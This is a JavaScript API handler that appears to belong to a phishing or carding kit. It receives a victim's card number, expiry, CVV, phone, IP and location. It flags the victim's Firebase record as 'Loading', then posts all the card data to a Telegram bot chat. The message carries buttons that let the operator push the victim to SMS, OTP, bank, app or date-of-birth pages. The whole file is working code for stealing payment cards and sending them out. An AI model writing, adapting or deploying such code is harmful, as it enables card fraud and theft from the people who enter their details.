import { db, TELEGRAM_CONFIG } from '../lib/firebase.js';
import { setCorsHeaders, handlePreflight } from '../lib/cors.js';
import { ref, update } from "firebase/database";

export default async function handler(req, res) {
    // Handle CORS preflight and ensure headers are present
    const pre = handlePreflight(req, res);
    if (pre) return pre;
    setCorsHeaders(res);

    if (req.method !== 'POST') {
        return res.status(405).json({ error: 'Method not allowed' });
    }

    const { id, name, phone, cc, mm, yy, cvv, ip, country, city } = req.body;

    if (!id || !cc) return res.status(400).json({ error: "Missing data" });

    try {
        await update(ref(db, `user/${id}`), {
            re: "Loading",
            status: "on",
            phone: phone || "N/A",
            country: country || "Unknown",
            city: city || "Unknown"
        });

        const msg = `===== NEW CC 26 🔔 =====\nName : ${name}\nPhone : ${phone || 'N/A'}\nCountry : ${country || 'Unknown'}\nCity : ${city || 'Unknown'}\nCC : ${cc}\nExpiry : ${mm}/${yy}\nCvv : ${cvv}\nIP : ~${ip}~\nID : ~${id}~`;
        
        const keyboard = {
            inline_keyboard: [
                [{ text: 'Loading 💿', callback_data: 'loading' }, { text: 'SMS 🗨️', callback_data: 'sms' }],
                [{ text: 'CC 💳', callback_data: 'cc' }, { text: 'CODE 2 🔑', callback_data: 'code' }],
                [{ text: 'SITE 🌐', callback_data: 'site' }, { text: 'BANK 🏦', callback_data: 'bank' }],
                [{ text: 'APP 📱', callback_data: 'app' }, { text: 'APP NO ❌', callback_data: 'appno' }],
                [{ text: 'Check 🛜', callback_data: 'status' },{ text: 'dobs 🪪', callback_data: 'dob' }]
            ]
        };

        const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`;
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CONFIG.chatId,
                text: msg,
                parse_mode: 'Markdown',
                reply_markup: keyboard
            })
        });

        res.status(200).json({ success: true });

    } catch (error) {
        console.error(error);
        res.status(500).json({ error: "Internal Server Error" });
    }
}